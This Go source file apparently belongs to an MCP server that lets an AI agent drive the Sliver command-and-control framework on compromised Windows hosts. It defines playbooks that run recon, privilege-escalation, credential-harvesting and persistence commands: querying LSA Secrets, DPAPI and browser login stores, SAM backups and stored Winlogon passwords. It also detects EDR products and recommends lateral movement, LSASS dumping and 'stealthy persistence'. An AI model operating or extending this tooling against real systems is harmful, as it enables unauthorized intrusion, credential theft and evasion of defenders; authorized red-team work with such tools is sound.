package mcpserver

import (
	"context"
	"fmt"
	"regexp"
	"sort"
	"strconv"
	"strings"

	"github.com/Ch1ngg/sliver-mcp/internal/opsec"
	"github.com/Ch1ngg/sliver-mcp/internal/state"
	"github.com/bishopfox/sliver/protobuf/commonpb"
	"github.com/bishopfox/sliver/protobuf/rpcpb"
	"github.com/bishopfox/sliver/protobuf/sliverpb"
	"github.com/modelcontextprotocol/go-sdk/mcp"
)

type playbookStep struct {
	name     string
	exe      string
	args     []string
	required bool
}

type playbookStepFailure struct {
	Step  string `json:"step"`
	Error string `json:"error"`
}

var initialReconPlaybookSteps = []playbookStep{
	{name: "whoami", exe: "whoami", args: []string{"/all"}, required: true},
	{name: "hostname", exe: "hostname", args: []string{}, required: true},
	{name: "systeminfo", exe: "systeminfo", args: []string{}, required: true},
	{name: "ipconfig", exe: "ipconfig", args: []string{"/all"}, required: true},
	{name: "netstat", exe: "netstat", args: []string{"-ano"}, required: true},
	{name: "arp", exe: "arp", args: []string{"-a"}, required: true},
	{name: "net_users", exe: "net", args: []string{"user"}, required: true},
	{name: "net_localgroup_admins", exe: "net", args: []string{"localgroup", "Administrators"}, required: true},
}

var privescCheckPlaybookSteps = []playbookStep{
	{name: "current_user", exe: "whoami", args: []string{"/priv"}},
	{name: "groups", exe: "whoami", args: []string{"/groups"}},
	{name: "local_admins", exe: "net", args: []string{"localgroup", "Administrators"}},
	{name: "uac_status", exe: "cmd.exe", args: []string{"/c", "reg", "query", `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`, "/v", "EnableLUA"}},
	{name: "uac_consent", exe: "cmd.exe", args: []string{"/c", "reg", "query", `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`, "/v", "ConsentPromptBehaviorAdmin"}},
	{name: "unquoted_services", exe: "cmd.exe", args: []string{"/c", "wmic", "service", "get", "name,displayname,pathname,startmode", "2>nul", "|", "findstr", "/i", "/v", `C:\Windows\\`, "|", "findstr", "/i", "/v", `"`}},
	{name: "always_install_elevated_hklm", exe: "cmd.exe", args: []string{"/c", "reg", "query", `HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer`, "/v", "AlwaysInstallElevated", "2>nul"}},
	{name: "always_install_elevated_hkcu", exe: "cmd.exe", args: []string{"/c", "reg", "query", `HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer`, "/v", "AlwaysInstallElevated", "2>nul"}},
	{name: "scheduled_tasks", exe: "schtasks", args: []string{"/query", "/fo", "LIST", "/v"}},
	{name: "auto_logon", exe: "cmd.exe", args: []string{"/c", "reg", "query", `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`, "/v", "DefaultPassword", "2>nul"}},
}

var credentialHarvestPlaybookSteps = []playbookStep{
	{name: "cmdkey_list", exe: "cmdkey", args: []string{"/list"}},
	{name: "vault_list", exe: "cmd.exe", args: []string{"/c", "vaultcmd", "/listcreds:Windows Credentials", "/all", "2>nul"}},
	{name: "wifi_profiles", exe: "cmd.exe", args: []string{"/c", "netsh", "wlan", "show", "profiles", "2>nul"}},
	{name: "sam_backup_check", exe: "cmd.exe", args: []string{"/c", "dir", `C:\Windows\Repair\SAM`, `C:\Windows\System32\config\RegBack\SAM`, "2>nul"}},
	{name: "lsa_registry", exe: "cmd.exe", args: []string{"/c", "reg", "query", `HKLM\SECURITY\Policy\Secrets`, "2>nul"}},
	{name: "dpapi_creds", exe: "cmd.exe", args: []string{"/c", "dir", "/a", "/s", `%APPDATA%\Microsoft\Credentials\`, "2>nul"}},
	{name: "chrome_logins", exe: "cmd.exe", args: []string{"/c", "dir", `%LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data`, "2>nul"}},
	{name: "edge_logins", exe: "cmd.exe", args: []string{"/c", "dir", `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default\Login Data`, "2>nul"}},
	{name: "firefox_profiles", exe: "cmd.exe", args: []string{"/c", "dir", `%APPDATA%\Mozilla\Firefox\Profiles\*\logins.json`, "2>nul"}},
}

var persistenceCheckPlaybookSteps = []playbookStep{
	{name: "run_keys_hklm", exe: "cmd.exe", args: []string{"/c", "reg", "query", `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`, "2>nul"}},
	{name: "run_keys_hkcu", exe: "cmd.exe", args: []string{"/c", "reg", "query", `HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`, "2>nul"}},
	{name: "runonce_hklm", exe: "cmd.exe", args: []string{"/c", "reg", "query", `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce`, "2>nul"}},
	{name: "runonce_hkcu", exe: "cmd.exe", args: []string{"/c", "reg", "query", `HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce`, "2>nul"}},
	{name: "startup_folder_user", exe: "cmd.exe", args: []string{"/c", "dir", `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\`, "2>nul"}},
	{name: "startup_folder_all", exe: "cmd.exe", args: []string{"/c", "dir", `C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\`, "2>nul"}},
	{name: "scheduled_tasks", exe: "schtasks", args: []string{"/query", "/fo", "LIST"}},
	{name: "services", exe: "cmd.exe", args: []string{"/c", "sc", "query", "state=", "all", "2>nul", "|", "findstr", "/i", "SERVICE_NAME DISPLAY_NAME STATE"}},
	{name: "wmi_subscriptions", exe: "cmd.exe", args: []string{"/c", "wmic", `/namespace:\\root\subscription`, "path", "__EventConsumer", "get", "Name,CommandLineTemplate", "2>nul"}},
	{name: "image_hijack", exe: "cmd.exe", args: []string{"/c", "reg", "query", `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options`, "2>nul"}},
	{name: "winlogon", exe: "cmd.exe", args: []string{"/c", "reg", "query", `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`, "/v", "Shell", "2>nul"}},
}

func (s *Service) runPlaybookSteps(ctx context.Context, sessionID string, steps []playbookStep) (map[string]string, []playbookStepFailure, error) {
	sections := make(map[string]string, len(steps)+1)
	failures := make([]playbookStepFailure, 0)
	for _, step := range steps {
		output, err := s.executeOnSession(ctx, sessionID, step.exe, step.args)
		if err != nil {
			if step.required {
				return nil, nil, fmt.Errorf("required step %s failed: %w", step.name, err)
			}
			sections[step.name] = fmt.Sprintf("(error: %v)", err)
			failures = append(failures, playbookStepFailure{Step: step.name, Error: err.Error()})
			continue
		}
		sections[step.name] = strings.TrimSpace(output)
	}
	return sections, failures, nil
}

func playbookResult(playbook string, summary any, sections map[string]string, failures []playbookStepFailure) *mcp.CallToolResult {
	value := map[string]any{
		"playbook": playbook,
		"summary":  summary,
		"sections": sections,
	}
	if len(failures) > 0 {
		value["errors"] = failures
	}
	return jsonResult(value)
}

func validPlaybookSection(sections map[string]string, name string) string {
	text := sections[name]
	if strings.HasPrefix(strings.TrimSpace(text), "(error:") {
		return ""
	}
	return text
}

type opsecDetection struct {
	Product string `json:"product"`
	Process string `json:"process"`
}

func detectSessionOPSEC(processes []*commonpb.Process) []opsecDetection {
	names := make([]string, 0, len(processes))
	for _, process := range processes {
		if process != nil {
			names = append(names, process.Executable)
		}
	}
	matches := opsec.Detect(names)
	products := make([]string, 0, len(matches))
	for product := range matches {
		products = append(products, product)
	}
	sort.Strings(products)
	detected := make([]opsecDetection, 0)
	for _, product := range products {
		processNames := append([]string(nil), matches[product]...)
		sort.Strings(processNames)
		for _, process := range processNames {
			detected = append(detected, opsecDetection{Product: product, Process: process})
		}
	}
	return detected
}

func (s *Service) sessionProcesses(ctx context.Context, sessionID string) (*sliverpb.Ps, error) {
	var result *sliverpb.Ps
	err := s.backend.Do(ctx, func(ctx context.Context, rpc rpcpb.SliverRPCClient) error {
		var err error
		result, err = rpc.Ps(ctx, &sliverpb.PsReq{Request: sessionRequest(sessionID)})
		return err
	})
	if err != nil {
		return nil, err
	}
	if result == nil {
		return nil, fmt.Errorf("ps returned no response")
	}
	if err := embeddedResponseError(result.Response, nil); err != nil {
		return nil, err
	}
	return result, nil
}

func formatProcessSample(processes []*commonpb.Process) string {
	var sample strings.Builder
	fmt.Fprintf(&sample, "(%d total)", len(processes))
	limit := len(processes)
	if limit > 50 {
		limit = 50
	}
	for _, process := range processes[:limit] {
		if process == nil {
			sample.WriteString("\n  PID=? ? (owner=?)")
			continue
		}
		fmt.Fprintf(&sample, "\n  PID=%d %s (owner=%s)", process.Pid, process.Executable, process.Owner)
	}
	return sample.String()
}

type initialReconSummary struct {
	Hostname             string   `json:"hostname"`
	Domain               string   `json:"domain"`
	Username             string   `json:"username"`
	IsAdmin              bool     `json:"is_admin"`
	OS                   string   `json:"os"`
	IPAddresses          []string `json:"ip_addresses"`
	ProcessCount         int      `json:"process_count"`
	EDRDetected          bool     `json:"edr_detected"`
	EDRProducts          []string `json:"edr_products"`
	OPSECError           string   `json:"opsec_error,omitempty"`
	RecommendedNextSteps []string `json:"recommended_next_steps"`
}

func summarizeInitialRecon(sections map[string]string, processCount int, detected []opsecDetection, opsecErr error) initialReconSummary {
	discovery := buildDiscoverySummary(map[string]string{
		"User Context":         sections["whoami"],
		"Hostname":             sections["hostname"],
		"System Info":          sections["systeminfo"],
		"Network Config":       sections["ipconfig"],
		"Local Administrators": sections["net_localgroup_admins"],
	})
	products := make([]string, 0, len(detected))
	warnings := make([]string, 0, len(detected))
	for _, detection := range detected {
		products = append(products, detection.Product)
		warnings = append(warnings, fmt.Sprintf("%s (%s)", detection.Product, detection.Process))
	}
	nextSteps := []string{"Run sliver_playbook_privesc_check to assess privilege escalation paths."}
	if opsecErr != nil {
		nextSteps = append([]string{"OPSEC scan failed - rerun sliver_opsec_check before high-risk tools."}, nextSteps...)
	} else if len(detected) > 0 {
		nextSteps = append([]string{"EDR detected - review sliver_opsec_check before high-risk tools."}, nextSteps...)
	}
	if discovery.IsAdmin {
		nextSteps = append(nextSteps, "Admin context detected - consider credential harvesting and lateral movement.")
	}
	summary := initialReconSummary{
		Hostname: discovery.Hostname, Domain: discovery.Domain, Username: discovery.Username,
		IsAdmin: discovery.IsAdmin, OS: discovery.OSName, IPAddresses: discovery.IPAddresses,
		ProcessCount: processCount, EDRDetected: opsecErr == nil && len(detected) > 0,
		EDRProducts: products, RecommendedNextSteps: nextSteps,
	}
	if opsecErr != nil {
		summary.OPSECError = opsecErr.Error()
	}
	if len(warnings) > 0 {
		sections["opsec_warning"] = "EDR/AV detected: " + strings.Join(warnings, ", ")
	}
	return summary
}

func (s *Service) logInitialReconToState(ctx context.Context, sessionID string, summary initialReconSummary) map[string]any {
	actions := make(map[string]any)
	if summary.Hostname == "" {
		actions["skipped"] = true
		actions["reason"] = "no hostname in summary"
		return actions
	}
	if s.state == nil {
		actions["error"] = errStateNotConfigured.Error()
		return actions
	}
	ip := ""
	if len(summary.IPAddresses) > 0 {
		ip = summary.IPAddresses[0]
	}
	accessLevel := "user"
	if summary.IsAdmin {
		accessLevel = "admin"
	}
	update, accessLogID, err := s.state.RegisterSessionTarget(ctx, state.Target{
		Hostname: summary.Hostname, IP: ip, OS: summary.OS, Domain: summary.Domain,
		AccessLevel: accessLevel, Notes: "Auto-discovered via initial_recon playbook",
	}, sessionID, "initial_recon", "active")
	if err != nil {
		actions["error"] = err.Error()
		return actions
	}
	actions["target"] = map[string]any{
		"action": update.Action, "target_id": update.TargetID, "hostname": update.Hostname, "reason": update.Reason,
	}
	actions["access_log_id"] = accessLogID
	return actions
}

func (s *Service) playbookInitialRecon(ctx context.Context, _ *mcp.CallToolRequest, input sessionIDInput) (*mcp.CallToolResult, any, error) {
	if err := validateRequired(input.SessionID, "session_id"); err != nil {
		return errorResult(err), nil, nil
	}
	sections, failures, err := s.runPlaybookSteps(ctx, input.SessionID, initialReconPlaybookSteps)
	if err != nil {
		return errorResult(err), nil, nil
	}
	processCount := 0
	detected := []opsecDetection{}
	processes, opsecErr := s.sessionProcesses(ctx, input.SessionID)
	if opsecErr != nil {
		sections["processes_sample"] = fmt.Sprintf("(error: %v)", opsecErr)
		failures = append(failures, playbookStepFailure{Step: "processes_sample", Error: opsecErr.Error()})
	} else {
		processCount = len(processes.Processes)
		sections["processes_sample"] = formatProcessSample(processes.Processes)
		detected = detectSessionOPSEC(processes.Processes)
	}
	summary := summarizeInitialRecon(sections, processCount, detected, opsecErr)
	value := map[string]any{
		"playbook": "initial_recon", "summary": summary, "sections": sections,
		"state_db": s.logInitialReconToState(ctx, input.SessionID, summary),
	}
	if len(failures) > 0 {
		value["errors"] = failures
	}
	return jsonResult(value), nil, nil
}

type privescSummary struct {
	IsAdmin               bool     `json:"is_admin"`
	UACEnabled            bool     `json:"uac_enabled"`
	AlwaysInstallElevated bool     `json:"always_install_elevated"`
	PotentialVectors      []string `json:"potential_vectors"`
	UnquotedServiceCount  int      `json:"unquoted_service_count"`
	RecommendedNextSteps  []string `json:"recommended_next_steps"`
}

func registryDWord(text, valueName string) (uint64, bool) {
	for _, line := range strings.Split(text, "\n") {
		if !strings.Contains(strings.ToLower(line), strings.ToLower(valueName)) || !strings.Contains(strings.ToUpper(line), "REG_DWORD") {
			continue
		}
		fields := strings.Fields(line)
		if len(fields) == 0 {
			continue
		}
		value, err := strconv.ParseUint(fields[len(fields)-1], 0, 64)
		if err == nil {
			return value, true
		}
	}
	return 0, false
}

var unquotedServicePathPattern = regexp.MustCompile(`(?i)(?:[a-z]:\\|\\\\)[^"\r\n]+?\.exe(?:\s|$)`)

func countUnquotedServices(text string) int {
	count := 0
	for _, line := range strings.Split(text, "\n") {
		location := unquotedServicePathPattern.FindStringIndex(line)
		if location == nil {
			continue
		}
		path := strings.TrimSpace(line[location[0]:location[1]])
		if (location[0] > 0 && line[location[0]-1] == '"') || !strings.Contains(path, " ") {
			continue
		}
		count++
	}
	return count
}

func hasEnabledAdministratorsGroup(groups string) bool {
	for _, line := range strings.Split(groups, "\n") {
		lower := strings.ToLower(line)
		if strings.Contains(lower, "group used for deny only") || strings.Contains(lower, "disabled") {
			continue
		}
		fields := strings.Fields(line)
		if len(fields) == 0 {
			continue
		}
		groupName := strings.ToLower(strings.Trim(fields[0], `"`))
		isAdministrators := strings.Contains(line, "S-1-5-32-544") || groupName == "administrators" || strings.HasSuffix(groupName, `\administrators`)
		if isAdministrators && strings.Contains(lower, "enabled") {
			return true
		}
	}
	return false
}

func summarizePrivesc(sections map[string]string) privescSummary {
	privileges := validPlaybookSection(sections, "current_user")
	groups := validPlaybookSection(sections, "groups")
	vectors := make([]string, 0)
	for _, line := range strings.Split(privileges, "\n") {
		if !strings.Contains(line, "Enabled") {
			continue
		}
		if strings.Contains(line, "SeImpersonatePrivilege") {
			vectors = append(vectors, "SeImpersonatePrivilege enabled (Potato-style attacks)")
		}
		if strings.Contains(line, "SeAssignPrimaryTokenPrivilege") {
			vectors = append(vectors, "SeAssignPrimaryTokenPrivilege enabled")
		}
	}
	uacValue, uacPresent := registryDWord(validPlaybookSection(sections, "uac_status"), "EnableLUA")
	hklm, hklmPresent := registryDWord(validPlaybookSection(sections, "always_install_elevated_hklm"), "AlwaysInstallElevated")
	hkcu, hkcuPresent := registryDWord(validPlaybookSection(sections, "always_install_elevated_hkcu"), "AlwaysInstallElevated")
	alwaysInstall := hklmPresent && hkcuPresent && hklm != 0 && hkcu != 0
	if alwaysInstall {
		vectors = append(vectors, "AlwaysInstallElevated set in HKLM and HKCU")
	}
	unquotedCount := countUnquotedServices(validPlaybookSection(sections, "unquoted_services"))
	if unquotedCount > 0 {
		vectors = append(vectors, fmt.Sprintf("%d potential unquoted service path(s)", unquotedCount))
	}
	isAdmin := hasEnabledAdministratorsGroup(groups)
	nextSteps := vectors
	if isAdmin {
		nextSteps = []string{"Already admin - focus on credential access and persistence."}
	} else if len(nextSteps) == 0 {
		nextSteps = []string{"No obvious privesc vectors found; review raw sections."}
	}
	return privescSummary{
		IsAdmin: isAdmin, UACEnabled: uacPresent && uacValue != 0, AlwaysInstallElevated: alwaysInstall,
		PotentialVectors: vectors, UnquotedServiceCount: unquotedCount, RecommendedNextSteps: nextSteps,
	}
}

func (s *Service) playbookPrivescCheck(ctx context.Context, _ *mcp.CallToolRequest, input sessionIDInput) (*mcp.CallToolResult, any, error) {
	if err := validateRequired(input.SessionID, "session_id"); err != nil {
		return errorResult(err), nil, nil
	}
	sections, failures, err := s.runPlaybookSteps(ctx, input.SessionID, privescCheckPlaybookSteps)
	if err != nil {
		return errorResult(err), nil, nil
	}
	return playbookResult("privesc_check", summarizePrivesc(sections), sections, failures), nil, nil
}

type credentialBrowserStores struct {
	Chrome  bool `json:"chrome"`
	Edge    bool `json:"edge"`
	Firefox bool `json:"firefox"`
}

type credentialHarvestSummary struct {
	StoredCredentials    int                     `json:"stored_credentials"`
	WiFiProfiles         int                     `json:"wifi_profiles"`
	SAMBackupPresent     bool                    `json:"sam_backup_present"`
	BrowserStores        credentialBrowserStores `json:"browser_stores"`
	ActionableFindings   []string                `json:"actionable_findings"`
	RecommendedNextSteps []string                `json:"recommended_next_steps"`
}

var windowsFileRecordPattern = regexp.MustCompile(`(?i)^\s*\d{1,2}/\d{1,2}/\d{4}\s+\d{1,2}:\d{2}(?::\d{2})?(?:\s+[AP]M)?\s+[0-9][0-9,]*\s+(.+?)\s*$`)

func directoryListsFile(text, filename string) bool {
	for _, line := range strings.Split(text, "\n") {
		trimmed := strings.TrimSpace(line)
		lower := strings.ToLower(trimmed)
		if trimmed == "" || strings.Contains(strings.ToUpper(trimmed), "<DIR>") ||
			strings.HasPrefix(lower, "volume ") || strings.HasPrefix(lower, "directory of") ||
			strings.HasPrefix(lower, "(error:") || strings.Contains(lower, "file not found") ||
			strings.Contains(lower, "cannot find") || strings.Contains(lower, "no files") ||
			strings.Contains(lower, "file(s)") || strings.Contains(lower, "dir(s)") {
			continue
		}
		match := windowsFileRecordPattern.FindStringSubmatch(trimmed)
		if len(match) == 2 && strings.EqualFold(match[1], filename) {
			return true
		}
	}
	return false
}

func summarizeCredentialHarvest(sections map[string]string) credentialHarvestSummary {
	cmdkey := validPlaybookSection(sections, "cmdkey_list")
	credentialCount := strings.Count(strings.ToLower(cmdkey), "target:")
	wifiCount := strings.Count(strings.ToLower(validPlaybookSection(sections, "wifi_profiles")), "all user profile")
	hasSAM := directoryListsFile(validPlaybookSection(sections, "sam_backup_check"), "SAM")
	browsers := credentialBrowserStores{
		Chrome:  directoryListsFile(validPlaybookSection(sections, "chrome_logins"), "Login Data"),
		Edge:    directoryListsFile(validPlaybookSection(sections, "edge_logins"), "Login Data"),
		Firefox: directoryListsFile(validPlaybookSection(sections, "firefox_profiles"), "logins.json"),
	}
	findings := make([]string, 0)
	if credentialCount > 0 {
		findings = append(findings, fmt.Sprintf("%d stored credential(s) in cmdkey", credentialCount))
	}
	if wifiCount > 0 {
		findings = append(findings, fmt.Sprintf("%d Wi-Fi profile(s)", wifiCount))
	}
	if hasSAM {
		findings = append(findings, "SAM backup file present")
	}
	if browsers.Chrome || browsers.Edge || browsers.Firefox {
		findings = append(findings, "Browser credential stores found")
	}
	nextSteps := []string{"No obvious credential stores found in quick scan."}
	if len(findings) > 0 {
		nextSteps = []string{
			"Review cmdkey and vault output for reusable credentials.",
			"Consider sliver_process_dump for LSASS after OPSEC check.",
		}
	}
	return credentialHarvestSummary{
		StoredCredentials: credentialCount, WiFiProfiles: wifiCount, SAMBackupPresent: hasSAM,
		BrowserStores: browsers, ActionableFindings: findings, RecommendedNextSteps: nextSteps,
	}
}

func (s *Service) playbookCredHarvest(ctx context.Context, _ *mcp.CallToolRequest, input sessionIDInput) (*mcp.CallToolResult, any, error) {
	if err := validateRequired(input.SessionID, "session_id"); err != nil {
		return errorResult(err), nil, nil
	}
	sections, failures, err := s.runPlaybookSteps(ctx, input.SessionID, credentialHarvestPlaybookSteps)
	if err != nil {
		return errorResult(err), nil, nil
	}
	return playbookResult("cred_harvest", summarizeCredentialHarvest(sections), sections, failures), nil, nil
}

type persistenceSummary struct {
	RunKeySectionsWithData        int      `json:"run_key_sections_with_data"`
	StartupFolderEntries          bool     `json:"startup_folder_entries"`
	WMISubscriptions              int      `json:"wmi_subscriptions"`
	ExistingPersistenceIndicators []string `json:"existing_persistence_indicators"`
	RecommendedNextSteps          []string `json:"recommended_next_steps"`
}

func registrySectionHasValues(text string) bool {
	for _, line := range strings.Split(text, "\n") {
		if strings.Contains(strings.ToUpper(line), " REG_") {
			return true
		}
	}
	return false
}

func startupFolderHasEntries(text string) bool {
	for _, line := range strings.Split(text, "\n") {
		trimmed := strings.TrimSpace(line)
		fields := strings.Fields(trimmed)
		if len(fields) < 4 || strings.Contains(strings.ToUpper(trimmed), "<DIR>") || !strings.Contains(fields[0], "/") {
			continue
		}
		month, errMonth := strconv.Atoi(strings.Split(fields[0], "/")[0])
		dayParts := strings.Split(fields[0], "/")
		day, errDay := 0, fmt.Errorf("invalid")
		if len(dayParts) == 3 {
			day, errDay = strconv.Atoi(dayParts[1])
		}
		if errMonth == nil && errDay == nil && month >= 1 && month <= 12 && day >= 1 && day <= 31 {
			return true
		}
	}
	return false
}

func wmiSubscriptionCount(text string) int {
	if text == "" {
		return 0
	}
	occurrences := strings.Count(text, "CommandLineTemplate")
	if occurrences > 1 {
		return occurrences - 1
	}
	if occurrences == 0 {
		return 0
	}
	count := 0
	for _, line := range strings.Split(text, "\n") {
		trimmed := strings.TrimSpace(line)
		if trimmed == "" || strings.Contains(trimmed, "CommandLineTemplate") || strings.Contains(strings.ToLower(trimmed), "no instance") || strings.Trim(trimmed, "-= ") == "" {
			continue
		}
		count++
	}
	return count
}

func summarizePersistence(sections map[string]string) persistenceSummary {
	runKeys := 0
	for _, key := range []string{"run_keys_hklm", "run_keys_hkcu", "runonce_hklm", "runonce_hkcu"} {
		if registrySectionHasValues(validPlaybookSection(sections, key)) {
			runKeys++
		}
	}
	startupEntries := false
	for _, key := range []string{"startup_folder_user", "startup_folder_all"} {
		startupEntries = startupEntries || startupFolderHasEntries(validPlaybookSection(sections, key))
	}
	wmiCount := wmiSubscriptionCount(validPlaybookSection(sections, "wmi_subscriptions"))
	existing := make([]string, 0)
	if runKeys > 0 {
		existing = append(existing, fmt.Sprintf("%d Run/RunOnce registry key(s) with entries", runKeys))
	}
	if startupEntries {
		existing = append(existing, "Startup folder entries present")
	}
	if wmiCount > 0 {
		existing = append(existing, fmt.Sprintf("%d WMI subscription(s)", wmiCount))
	}
	return persistenceSummary{
		RunKeySectionsWithData: runKeys, StartupFolderEntries: startupEntries, WMISubscriptions: wmiCount,
		ExistingPersistenceIndicators: existing,
		RecommendedNextSteps: []string{
			"Review Run keys and scheduled tasks for implant persistence opportunities.",
			"Check services and WMI subscriptions for stealthy persistence options.",
		},
	}
}

func (s *Service) playbookPersistCheck(ctx context.Context, _ *mcp.CallToolRequest, input sessionIDInput) (*mcp.CallToolResult, any, error) {
	if err := validateRequired(input.SessionID, "session_id"); err != nil {
		return errorResult(err), nil, nil
	}
	sections, failures, err := s.runPlaybookSteps(ctx, input.SessionID, persistenceCheckPlaybookSteps)
	if err != nil {
		return errorResult(err), nil, nil
	}
	return playbookResult("persist_check", summarizePersistence(sections), sections, failures), nil, nil
}

func (s *Service) registerPlaybookTools() {
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_playbook_initial_recon", Description: "Run initial recon with process/OPSEC summary and state DB logging."}, s.playbookInitialRecon)
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_playbook_privesc_check", Description: "Assess common Windows privilege escalation paths."}, s.playbookPrivescCheck)
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_playbook_cred_harvest", Description: "Enumerate cached credentials and browser credential stores without dumping LSASS."}, s.playbookCredHarvest)
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_playbook_persist_check", Description: "Assess common Windows persistence locations."}, s.playbookPersistCheck)
}
